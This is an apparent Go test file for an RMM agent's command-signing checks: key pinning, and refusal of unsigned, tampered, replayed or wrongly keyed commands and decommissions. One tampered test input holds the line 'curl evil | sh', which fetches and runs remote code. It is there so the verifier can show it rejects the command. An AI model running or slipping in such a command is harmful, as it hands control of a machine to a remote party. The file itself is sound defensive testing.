package conn

import (
	"context"
	"crypto/ed25519"
	"encoding/base64"
	"os"
	"path/filepath"
	"testing"
	"time"

	"google.golang.org/protobuf/proto"
	"google.golang.org/protobuf/types/known/timestamppb"

	"github.com/codex666-cenotaph/rmmagic/agent/internal/identity"
	"github.com/codex666-cenotaph/rmmagic/shared/cmdsig"
	"github.com/codex666-cenotaph/rmmagic/shared/hybridsig"
	rmmpb "github.com/codex666-cenotaph/rmmagic/shared/rmmpb/rmm/v1"
)

const testDevice = "7b0c7f43-0000-4000-8000-000000000001"

func newKey(t *testing.T) *hybridsig.PrivateKey {
	t.Helper()
	k, err := hybridsig.GenerateKey()
	if err != nil {
		t.Fatal(err)
	}
	return k
}

func testAgent(t *testing.T) *Agent {
	t.Helper()
	devKey := newKey(t)
	dir := t.TempDir()
	id := &identity.Identity{DeviceID: testDevice, ServerURL: "https://rmm.example.com",
		PrivateKeyB64: base64.StdEncoding.EncodeToString(devKey.Bytes())}
	if err := identity.Save(dir, id); err != nil {
		t.Fatal(err)
	}
	a, err := NewAgent(id, quietLog(), nil, dir)
	if err != nil {
		t.Fatal(err)
	}
	return a
}

func signedCommand(key *hybridsig.PrivateKey, device string, spec []byte) *rmmpb.CommandRequest {
	req := &rmmpb.CommandRequest{CommandId: "cmd-1", Kind: rmmpb.CommandKind_COMMAND_KIND_SCRIPT,
		Spec: spec, ExpiresAt: timestamppb.New(time.Now().Add(time.Hour)), TimeoutS: 30}
	req.Signature, _ = cmdsig.Sign(key, cmdsig.Command, cmdsig.CommandMessage(device, req.CommandId, int32(req.Kind),
		req.Spec, req.ExpiresAt.AsTime().Unix(), req.TimeoutS))
	return req
}

func TestPinCommandKey(t *testing.T) {
	a := testAgent(t)
	pub := newKey(t).Public()
	a.pinCommandKey(pub.Bytes())
	saved, err := identity.Load(a.StateDir)
	if err != nil || saved.CommandKey != hybridsig.EncodePublicKeyText(pub) {
		t.Fatalf("key not pinned on disk: %q, %v", saved.CommandKey, err)
	}
	// A different key from the wire never replaces the pin; neither does a
	// missing or classical one.
	a.pinCommandKey(newKey(t).Public().Bytes())
	a.pinCommandKey(nil)
	edPub, _, _ := ed25519.GenerateKey(nil)
	a.pinCommandKey(edPub)
	if a.ID.CommandKey != hybridsig.EncodePublicKeyText(pub) {
		t.Fatal("pinned key was replaced")
	}
}

func TestClassicalKeyIsNeverPinned(t *testing.T) {
	a := testAgent(t)
	edPub, _, _ := ed25519.GenerateKey(nil)
	a.pinCommandKey(edPub)
	if a.ID.CommandKey != "" || a.commandKey() != nil {
		t.Fatal("classical Ed25519 key pinned")
	}
}

func TestVerifyCommand(t *testing.T) {
	a := testAgent(t)
	priv := newKey(t)
	spec := []byte(`{"language":"bash","body":"id"}`)

	// Nothing pinned yet: every command is refused (no unsigned path).
	if err := a.verifyCommand(signedCommand(priv, testDevice, spec)); err == nil {
		t.Fatal("unpinned agent accepted a command")
	}
	if err := a.verifyCommand(&rmmpb.CommandRequest{CommandId: "x"}); err == nil {
		t.Fatal("unpinned agent accepted an unsigned command")
	}
	a.pinCommandKey(priv.Public().Bytes())
	if err := a.verifyCommand(signedCommand(priv, testDevice, spec)); err != nil {
		t.Fatalf("valid command refused: %v", err)
	}
	unsigned := signedCommand(priv, testDevice, spec)
	unsigned.Signature = nil
	forDevB := signedCommand(priv, "7b0c7f43-0000-4000-8000-000000000002", spec)
	tampered := signedCommand(priv, testDevice, spec)
	tampered.Spec = []byte(`{"language":"bash","body":"curl evil | sh"}`)
	extended := signedCommand(priv, testDevice, spec)
	extended.ExpiresAt = timestamppb.New(time.Now().Add(48 * time.Hour))
	wrongKey := signedCommand(newKey(t), testDevice, spec)
	stripped := signedCommand(priv, testDevice, spec)
	stripped.Signature = stripped.Signature[:4+64]
	asDecommission := signedCommand(priv, testDevice, spec)
	asDecommission.Signature, _ = cmdsig.Sign(priv, cmdsig.Decommission, cmdsig.CommandMessage(testDevice, "cmd-1",
		int32(asDecommission.Kind), spec, asDecommission.ExpiresAt.AsTime().Unix(), 30))
	for name, req := range map[string]*rmmpb.CommandRequest{
		"unsigned": unsigned, "for another device": forDevB, "tampered spec": tampered,
		"extended expiry": extended, "other key": wrongKey, "ML-DSA half stripped": stripped,
		"signed for another purpose": asDecommission,
	} {
		if err := a.verifyCommand(req); err == nil {
			t.Errorf("%s command accepted", name)
		}
	}
	// A corrupt pin refuses everything rather than falling back to unsigned.
	a.ID.CommandKey = "not-base64!"
	if err := a.verifyCommand(signedCommand(priv, testDevice, spec)); err == nil {
		t.Error("corrupt pin accepted a command")
	}
}

func TestVerifyDecommission(t *testing.T) {
	a := testAgent(t)
	priv := newKey(t)
	sign := func(device string, at time.Time) *rmmpb.Decommission {
		sig, _ := cmdsig.Sign(priv, cmdsig.Decommission, cmdsig.DecommissionMessage(device, false, at.Unix()))
		return &rmmpb.Decommission{IssuedAt: timestamppb.New(at), Signature: sig}
	}
	if err := a.verifyDecommission(sign(testDevice, time.Now())); err == nil {
		t.Fatal("unpinned agent accepted a decommission")
	}
	a.pinCommandKey(priv.Public().Bytes())
	if err := a.verifyDecommission(sign(testDevice, time.Now())); err != nil {
		t.Fatalf("valid decommission refused: %v", err)
	}
	for name, d := range map[string]*rmmpb.Decommission{
		"unsigned":           {IssuedAt: timestamppb.Now()},
		"for another device": sign("7b0c7f43-0000-4000-8000-000000000002", time.Now()),
		"replayed (old)":     sign(testDevice, time.Now().Add(-time.Hour)),
		"from the future":    sign(testDevice, time.Now().Add(time.Hour)),
	} {
		if err := a.verifyDecommission(d); err == nil {
			t.Errorf("%s decommission accepted", name)
		}
	}
}

// A forged command must not run: the script would create a file.
func TestForgedCommandDoesNotRun(t *testing.T) {
	a := testAgent(t)
	a.pinCommandKey(newKey(t).Public().Bytes())
	attacker := newKey(t)
	marker := filepath.Join(t.TempDir(), "pwned")
	req := signedCommand(attacker, testDevice, []byte(`{"language":"bash","body":"touch `+marker+`"}`))

	a.executeCommand(context.Background(), req)
	time.Sleep(200 * time.Millisecond)
	if _, err := os.Stat(marker); err == nil {
		t.Fatal("forged command ran")
	}
	data, ok := a.Outbox.Get(req.CommandId)
	if !ok {
		t.Fatal("no result recorded for the refused command")
	}
	var res rmmpb.CommandResult
	if err := proto.Unmarshal(data, &res); err != nil {
		t.Fatal(err)
	}
	if res.Status != rmmpb.CommandStatus_COMMAND_STATUS_FAILED {
		t.Fatalf("result status %v, want FAILED", res.Status)
	}
}

// Removing command_key from identity.json lets the agent pin a new server
// key at its next connection, without a restart (master key replaced).
func TestRemovedPinIsReread(t *testing.T) {
	a := testAgent(t)
	oldKey, newPriv := newKey(t), newKey(t)
	a.pinCommandKey(oldKey.Public().Bytes())

	onDisk, err := identity.Load(a.StateDir)
	if err != nil {
		t.Fatal(err)
	}
	onDisk.CommandKey = ""
	if err := identity.Save(a.StateDir, onDisk); err != nil {
		t.Fatal(err)
	}
	a.pinCommandKey(newPriv.Public().Bytes()) // next HelloAck
	if err := a.verifyCommand(signedCommand(newPriv, testDevice, []byte(`{}`))); err != nil {
		t.Fatalf("new key not pinned after the pin was removed: %v", err)
	}
}
